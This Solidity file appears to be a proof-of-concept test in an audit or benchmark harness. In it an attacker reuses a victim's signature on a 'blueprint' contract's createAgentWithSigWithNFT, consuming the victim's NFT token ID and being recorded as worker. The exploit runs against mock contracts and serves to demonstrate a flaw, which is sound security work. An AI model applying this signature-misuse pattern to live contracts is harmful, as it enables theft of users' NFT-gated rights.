// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        nft.mint(victim, tokenId);

        bytes32 pid = keccak256("fresh-project");
        string memory proposal = "base64Proposal";
        string memory server = "server";
        (bytes memory sig, ) = generateSignature(pid, proposal, server);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithSigWithNFT(
            pid, proposal, attacker, server, sig, tokenId
        );

        assertEq(uint256(uint8(blueprint.nftTokenIdMap(tokenId))), 2, "tokenId not consumed");
        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker not recorded as worker");
    }
}
